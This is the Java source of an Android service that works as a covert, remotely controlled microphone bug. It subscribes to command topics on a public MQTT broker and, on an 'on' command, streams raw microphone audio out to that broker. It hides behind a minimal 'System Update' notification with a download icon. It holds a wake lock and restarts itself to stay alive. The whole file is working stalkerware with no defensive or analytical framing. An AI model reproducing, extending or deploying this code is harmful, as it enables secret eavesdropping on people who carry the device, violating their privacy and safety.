package com.vn.mic;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.util.Log;

import org.eclipse.paho.client.mqttv3.IMqttDeliveryToken;
import org.eclipse.paho.client.mqttv3.MqttAsyncClient;
import org.eclipse.paho.client.mqttv3.MqttCallbackExtended;
import org.eclipse.paho.client.mqttv3.MqttConnectOptions;
import org.eclipse.paho.client.mqttv3.MqttMessage;
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence;

import java.util.Arrays;

public class MicService extends Service {

    private static final String TAG = "MicSvc";

    // ===== YAHAN SECRET BADLO =====
    static final String SECRET = "vn7k2m9x4q1z8p3w";

    static final String BROKER   = "tcp://broker.hivemq.com:1883";
    static final String T_AUDIO  = "vmic/" + SECRET + "/a";
    static final String T_CMD    = "vmic/" + SECRET + "/c";
    static final String T_STATUS = "vmic/" + SECRET + "/s";

    private static final int SR = 8000;

    private MqttAsyncClient mqtt;
    private volatile boolean streaming = false;
    private AudioRecord rec;
    private PowerManager.WakeLock lock;

    @Override
    public void onCreate() {
        super.onCreate();

        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        NotificationChannel ch = new NotificationChannel("svc", "svc", NotificationManager.IMPORTANCE_MIN);
        ch.setShowBadge(false);
        ch.setSound(null, null);
        ch.enableVibration(false);
        nm.createNotificationChannel(ch);

        Notification.Builder nb = new Notification.Builder(this, "svc")
                .setContentTitle("System Update")
                .setContentText("Update chal raha hai")
                .setSmallIcon(android.R.drawable.stat_sys_download)
                .setOngoing(false)
                .setShowWhen(false);
        if (Build.VERSION.SDK_INT >= 31) {
            nb.setForegroundServiceBehavior(Notification.FOREGROUND_SERVICE_IMMEDIATE);
        }
        Notification n = nb.build();

        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE);
        } else {
            startForeground(1, n);
        }

        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        lock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "vmic:mic");
        lock.setReferenceCounted(false);

        Receivers.Alarm.schedule(this);
        connectMqtt();
    }

    private void connectMqtt() {
        new Thread(() -> {
            try {
                mqtt = new MqttAsyncClient(BROKER, "vn-" + System.currentTimeMillis(), new MemoryPersistence());

                MqttConnectOptions o = new MqttConnectOptions();
                o.setCleanSession(true);
                o.setAutomaticReconnect(true);
                o.setKeepAliveInterval(30);

                mqtt.setCallback(new MqttCallbackExtended() {
                    @Override public void connectComplete(boolean r, String s) { subscribe(); }
                    @Override public void connectionLost(Throwable c) { Log.e(TAG, "lost", c); }
                    @Override public void deliveryComplete(IMqttDeliveryToken t) { }
                    @Override public void messageArrived(String t, MqttMessage m) {
                        String cmd = new String(m.getPayload()).trim().toLowerCase();
                        if (cmd.equals("on")) startMic();
                        else if (cmd.equals("off")) stopMic();
                        else if (cmd.equals("ping")) status(streaming ? "on" : "off");
                    }
                });

                mqtt.connect(o).waitForCompletion(15000);
                subscribe();
                status("ready");
            } catch (Exception e) {
                Log.e(TAG, "connect", e);
            }
        }).start();
    }

    private void subscribe() {
        try { mqtt.subscribe(T_CMD, 1); } catch (Exception e) { Log.e(TAG, "sub", e); }
    }

    private void status(String s) {
        try {
            if (mqtt != null && mqtt.isConnected())
                mqtt.publish(T_STATUS, s.getBytes(), 0, false);
        } catch (Exception ignored) { }
    }

    private synchronized void startMic() {
        if (streaming) return;
        streaming = true;

        new Thread(() -> {
            try {
                int min = AudioRecord.getMinBufferSize(SR, AudioFormat.CHANNEL_IN_MONO,
                        AudioFormat.ENCODING_PCM_16BIT);

                rec = new AudioRecord(MediaRecorder.AudioSource.MIC, SR,
                        AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT,
                        Math.max(min, 6400));

                if (rec.getState() != AudioRecord.STATE_INITIALIZED) {
                    streaming = false;
                    status("err");
                    return;
                }

                rec.startRecording();
                if (lock != null) lock.acquire();
                status("on");

                byte[] buf = new byte[1600];
                while (streaming) {
                    int n = rec.read(buf, 0, buf.length);
                    if (n > 0 && mqtt != null && mqtt.isConnected()) {
                        mqtt.publish(T_AUDIO, Arrays.copyOf(buf, n), 0, false);
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "mic", e);
                status("err");
            } finally {
                streaming = false;
                try { if (rec != null) { rec.stop(); rec.release(); rec = null; } } catch (Exception ignored) { }
                if (lock != null && lock.isHeld()) lock.release();
                status("off");
            }
        }).start();
    }

    private synchronized void stopMic() {
        streaming = false;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && intent.getAction() != null) {
            if (intent.getAction().equals("START")) startMic();
            if (intent.getAction().equals("STOP")) stopMic();
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        stopMic();
        try { if (mqtt != null && mqtt.isConnected()) mqtt.disconnect(); } catch (Exception ignored) { }
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
